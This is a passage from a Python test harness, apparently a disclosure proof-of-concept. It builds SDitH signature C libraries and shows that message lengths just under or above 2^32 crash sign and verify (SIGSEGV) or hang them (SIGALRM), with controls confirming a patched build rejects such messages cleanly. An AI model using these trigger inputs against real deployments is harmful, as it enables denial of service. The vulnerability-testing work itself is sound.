                f"      {rep[:4]}_* (4 sets): prefix = 1 + {m['lambda_bytes']} + "
                f"{m['rsd_codim_bytes']} + {2 * m['lambda_bytes']} + {m['cz_bytes']} = "
                f"{m['prefix_bytes']} B, rate = {m['rate_bytes']} B -> "
                f"byteIOIndex = {m['byte_io_index']} "
                f"(SIGSEGV [2^32-{m['byte_io_index']}, 2^32-1]; "
                f"hang [2^32, 2^32+{m['hang_max_offset']}])"
            )

    with tempfile.TemporaryDirectory(prefix="sdith18_") as td_str:
        td = Path(td_str)

        # 3. Host guard
        ok_host, reason, has_avx2 = run_host_guard(td)
        if not ok_host:
            print(f"SKIP: {CANDIDATE}: {reason}")
            return 77
        if not args.json:
            opt_mode = (
                "live AVX2+AES-NI+PCLMULQDQ runtime + 12-dir source pin"
                if has_avx2 else
                "12-dir source pin only (host lacks x86-64 AVX2/AES-NI/PCLMULQDQ)"
            )
            print(f"[2/4] Host guard (64-bit size_t, 32-bit unsigned int, cmake/gcc/make, ~4.1 GiB MAP_NORESERVE): OK ({opt_mode})")

        driver_src = td / "witness_driver.c"
        driver_src.write_text(WITNESS_DRIVER_C)
        fixture_dir = td / "fixtures"
        fixture_dir.mkdir()

        # Because src/ and lib/ are verified byte-identical across all 12
        # Reference_Implementation directories (and across all 12
        # Optimized_Implementation directories) and libsdith.a exports all 12
        # parameter structs, one unmodified Reference CMake build exercises
        # cat1_fast, cat3_fast, and cat5_fast identically.
        build_specs: list[tuple[str, Path, bool]] = [
            ("ref", REF_ROOT / "cat1_fast", False),
            ("patched_ref", REF_ROOT / "cat1_fast", True),
        ]
        if has_avx2:
            build_specs.append(("opt", OPT_ROOT / "cat1_fast", False))

        t_b0 = time.monotonic()
        exes: dict[str, Path] = {}
        with concurrent.futures.ThreadPoolExecutor(max_workers=len(build_specs)) as pool:
            futs = {
                pool.submit(build_target_tree, src, td / tag, driver_src, patch): tag
                for tag, src, patch in build_specs
            }
            for fut in concurrent.futures.as_completed(futs):
                tag = futs[fut]
                exes[tag] = fut.result()
        build_sec = time.monotonic() - t_b0

        # Live C verification of all 12 parameter sets' Hash_piop sponge.byteIOIndex
        verify_live_12_sets(exes["ref"], parsed_sets)

        # Prepare honest keys/signatures + keyless zero-seed GGM+PoW signatures in parallel
        prep_jobs: list[tuple[str, str, Path]] = [
            ("ref", "cat1_fast", fixture_dir),
            ("ref", "cat3_fast", fixture_dir),
            ("ref", "cat5_fast", fixture_dir),
            ("patched_ref", "cat1_fast", td / "fix_patched"),
        ]
        (td / "fix_patched").mkdir()
        if has_avx2:
            (td / "fix_opt").mkdir()
            prep_jobs.append(("opt", "cat1_fast", td / "fix_opt"))

        def run_prepare(job: tuple[str, str, Path]) -> None:
            tag, pset, fdir = job
            pr = subprocess.run(
                [str(exes[tag]), "prepare", pset, str(fdir)],
                capture_output=True, text=True,
            )
            if pr.returncode != 0:
                raise AssertionError(
                    f"honest/keyless prepare failed on {tag}/{pset}: "
                    f"rc={pr.returncode} out={pr.stdout} err={pr.stderr}"
                )

        with concurrent.futures.ThreadPoolExecutor(max_workers=len(prep_jobs)) as pool:
            for fut in [pool.submit(run_prepare, j) for j in prep_jobs]:
                fut.result()

        # Confirm patched Reference (and Optimized when present) emit
        # byte-identical honest keys and signatures on short messages.
        for extra_dir in [td / "fix_patched"] + ([td / "fix_opt"] if has_avx2 else []):
            for suffix in ("pk", "sk", "sig_valid"):
                if (extra_dir / f"cat1_fast.{suffix}").read_bytes() != (
                    fixture_dir / f"cat1_fast.{suffix}"
                ).read_bytes():
                    raise AssertionError(
                        f"{extra_dir.name} cat1_fast.{suffix} diverged from Reference"
                    )

        if not args.json:
            print(
                f"[3/4] Built {len(exes)} clean-checkout CMake Release targets in {build_sec:.2f}s; "
                f"live 12-set C byteIOIndex (167 / 107 / 53) and honest/keyless fixtures: OK"
            )

        # 4. Concurrent C runtime witnesses (SIGSEGV, SIGALRM, and 4 GiB controls)
        # Tuple format: (label, tag, pset, op, mlen, alarm_s, expected_kind, expected_val)
        cases: list[tuple[str, str, str, str, int, int, str, int]] = [
            # Category I Reference (B = 167, R = 168)
            ("ref_cat1_verify_valid_2^32-167", "ref", "cat1_fast", "verify_valid", TWO32 - 167, 15, "signal", -signal.SIGSEGV),
            ("ref_cat1_verify_valid_2^32-1", "ref", "cat1_fast", "verify_valid", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
            ("ref_cat1_verify_keyless_2^32-167", "ref", "cat1_fast", "verify_keyless", TWO32 - 167, 15, "signal", -signal.SIGSEGV),
            ("ref_cat1_verify_keyless_2^32-1", "ref", "cat1_fast", "verify_keyless", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
            ("ref_cat1_sign_2^32-167", "ref", "cat1_fast", "sign", TWO32 - 167, 15, "signal", -signal.SIGSEGV),
            ("ref_cat1_sign_2^32-1", "ref", "cat1_fast", "sign", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
            ("ref_cat1_verify_valid_2^32_hang", "ref", "cat1_fast", "verify_valid", TWO32, 1, "signal", -signal.SIGALRM),
            ("ref_cat1_verify_keyless_2^32_hang", "ref", "cat1_fast", "verify_keyless", TWO32, 1, "signal", -signal.SIGALRM),
            ("ref_cat1_sign_2^32_hang", "ref", "cat1_fast", "sign", TWO32, 1, "signal", -signal.SIGALRM),

            # Category III Reference (B = 107, R = 136, R - B - 1 = 28)
            ("ref_cat3_verify_valid_2^32-107", "ref", "cat3_fast", "verify_valid", TWO32 - 107, 15, "signal", -signal.SIGSEGV),
            ("ref_cat3_verify_valid_2^32-1", "ref", "cat3_fast", "verify_valid", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
            ("ref_cat3_verify_keyless_2^32-107", "ref", "cat3_fast", "verify_keyless", TWO32 - 107, 15, "signal", -signal.SIGSEGV),
            ("ref_cat3_sign_2^32-107", "ref", "cat3_fast", "sign", TWO32 - 107, 15, "signal", -signal.SIGSEGV),
            ("ref_cat3_sign_2^32-1", "ref", "cat3_fast", "sign", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
            ("ref_cat3_verify_valid_2^32_hang", "ref", "cat3_fast", "verify_valid", TWO32, 1, "signal", -signal.SIGALRM),
            ("ref_cat3_verify_valid_2^32+10_hang", "ref", "cat3_fast", "verify_valid", TWO32 + 10, 1, "signal", -signal.SIGALRM),
            ("ref_cat3_verify_valid_2^32+28_hang", "ref", "cat3_fast", "verify_valid", TWO32 + 28, 1, "signal", -signal.SIGALRM),
            ("ref_cat3_verify_keyless_2^32+10_hang", "ref", "cat3_fast", "verify_keyless", TWO32 + 10, 1, "signal", -signal.SIGALRM),

            # Category V Reference (B = 53, R = 136, R - B - 1 = 82)
            ("ref_cat5_verify_valid_2^32-53", "ref", "cat5_fast", "verify_valid", TWO32 - 53, 15, "signal", -signal.SIGSEGV),
            ("ref_cat5_verify_valid_2^32-1", "ref", "cat5_fast", "verify_valid", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
            ("ref_cat5_verify_keyless_2^32-53", "ref", "cat5_fast", "verify_keyless", TWO32 - 53, 15, "signal", -signal.SIGSEGV),
            ("ref_cat5_sign_2^32-53", "ref", "cat5_fast", "sign", TWO32 - 53, 15, "signal", -signal.SIGSEGV),
            ("ref_cat5_sign_2^32-1", "ref", "cat5_fast", "sign", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
            ("ref_cat5_verify_valid_2^32_hang", "ref", "cat5_fast", "verify_valid", TWO32, 1, "signal", -signal.SIGALRM),
            ("ref_cat5_verify_valid_2^32+10_hang", "ref", "cat5_fast", "verify_valid", TWO32 + 10, 1, "signal", -signal.SIGALRM),
            ("ref_cat5_verify_valid_2^32+82_hang", "ref", "cat5_fast", "verify_valid", TWO32 + 82, 1, "signal", -signal.SIGALRM),
            ("ref_cat5_verify_keyless_2^32+10_hang", "ref", "cat5_fast", "verify_keyless", TWO32 + 10, 1, "signal", -signal.SIGALRM),

            # Controls: unpatched 2^32 - 168 (2^32 - B - 1) and patched 2^32 - 167 & 2^32
            ("ctrl_unpatched_ref_cat1_2^32-168", "ref", "cat1_fast", "verify_valid", TWO32 - 168, 60, "verify", 0),
            ("ctrl_patched_ref_cat1_2^32-167", "patched_ref", "cat1_fast", "verify_valid", TWO32 - 167, 60, "verify", 0),
            ("ctrl_patched_ref_cat1_2^32", "patched_ref", "cat1_fast", "verify_valid", TWO32, 60, "verify", 0),
        ]

        if has_avx2:
            cases.extend([
                ("opt_cat1_verify_valid_2^32-167", "opt", "cat1_fast", "verify_valid", TWO32 - 167, 15, "signal", -signal.SIGSEGV),
                ("opt_cat1_verify_valid_2^32-1", "opt", "cat1_fast", "verify_valid", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
                ("opt_cat1_verify_keyless_2^32-167", "opt", "cat1_fast", "verify_keyless", TWO32 - 167, 15, "signal", -signal.SIGSEGV),
                ("opt_cat1_sign_2^32-167", "opt", "cat1_fast", "sign", TWO32 - 167, 15, "signal", -signal.SIGSEGV),
                ("opt_cat1_sign_2^32-1", "opt", "cat1_fast", "sign", TWO32 - 1, 15, "signal", -signal.SIGSEGV),
                ("opt_cat1_verify_valid_2^32_hang", "opt", "cat1_fast", "verify_valid", TWO32, 1, "signal", -signal.SIGALRM),
                ("opt_cat1_sign_2^32_hang", "opt", "cat1_fast", "sign", TWO32, 1, "signal", -signal.SIGALRM),
            ])

        def run_case(case: tuple[str, str, str, str, int, int, str, int]) -> dict:
            label, tag, pset, op, mlen, alarm_s, exp_kind, exp_val = case
            c0 = time.monotonic()
            proc = subprocess.run(
                [str(exes[tag]), "run", pset, str(fixture_dir), op, str(mlen), str(alarm_s)],
                capture_output=True,
                text=True,
            )
            dt = round(time.monotonic() - c0, 3)
            if proc.returncode == 77:
                return {"label": label, "skip": True, "seconds": dt}
            if exp_kind == "signal":
                if proc.returncode != exp_val:
                    raise AssertionError(
                        f"{label}: expected signal rc={exp_val}, got rc={proc.returncode} "
                        f"(out={proc.stdout.strip()!r}, err={proc.stderr.strip()!r})"
                    )
                return {
                    "label": label,
                    "rc": proc.returncode,
                    "seconds": dt,
                    "status": "PASS",
                }
            if proc.returncode != 0 or f"RESULT={exp_val}" not in proc.stdout:
                raise AssertionError(
                    f"{label}: expected rc=0 with RESULT={exp_val}, got rc={proc.returncode} "
                    f"(out={proc.stdout.strip()!r}, err={proc.stderr.strip()!r})"
                )
            return {
                "label": label,
                "rc": proc.returncode,
                "result": exp_val,
                "seconds": dt,
                "status": "PASS",
            }

        # Launch slow 4 GiB full-absorption controls first in the worker pool so
        # all fast crash/hang checks run alongside them without queuing delay.
        ordered_cases = sorted(cases, key=lambda c: 0 if c[6] == "verify" else 1)
        t_r0 = time.monotonic()
        results_by_label: dict[str, dict] = {}
        workers = min(8, max(4, os.cpu_count() or 4))
        with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
            fut_map = {pool.submit(run_case, c): c[0] for c in ordered_cases}
            for fut in concurrent.futures.as_completed(fut_map):
                rec = fut.result()
                if rec.get("skip"):
                    print(f"SKIP: {CANDIDATE}: child mmap returned 77 on {rec['label']}")
                    return 77
                results_by_label[rec["label"]] = rec
        run_sec = time.monotonic() - t_r0

    total_sec = time.monotonic() - t_start
    ordered_results = [results_by_label[c[0]] for c in cases]
    n_segv = sum(1 for c in cases if c[7] == -signal.SIGSEGV)
    n_alrm = sum(1 for c in cases if c[7] == -signal.SIGALRM)
    n_ctrl = sum(1 for c in cases if c[6] == "verify")

    summary = {
        "candidate": CANDIDATE,
        "status": "PASS",
        "pinned": pin_info,
        "has_avx2_runtime": has_avx2,
        "build_seconds": round(build_sec, 3),
        "witness_seconds": round(run_sec, 3),
        "total_seconds": round(total_sec, 3),
        "counts": {
            "sigsegv_witnesses": n_segv,
            "sigalrm_hang_witnesses": n_alrm,
            "full_4gib_clean_controls": n_ctrl,
            "total_cases": len(cases),
        },
        "results": ordered_results,
    }

    if args.json:
        print(json.dumps(summary, indent=2))
    else:
        print(
            f"[4/4] Runtime witnesses ({len(cases)}/{len(cases)} PASS in {run_sec:.2f}s): "
            f"{n_segv} SIGSEGV crashes, {n_alrm} SIGALRM infinite-loop hangs, "
            f"{n_ctrl} full ~4 GiB clean-rejection controls"
        )
        for c in cases:
            rec = results_by_label[c[0]]
            detail = (
                f"rc={rec['rc']}" if "result" not in rec
                else f"rc=0, RESULT={rec['result']}"
            )
            print(f"      PASS {rec['label']}: {detail} ({rec['seconds']:.3f}s)")
        print(f"PASS {CANDIDATE} ({total_sec:.2f}s total)")

    return 0


if __name__ == "__main__":
    sys.exit(main())
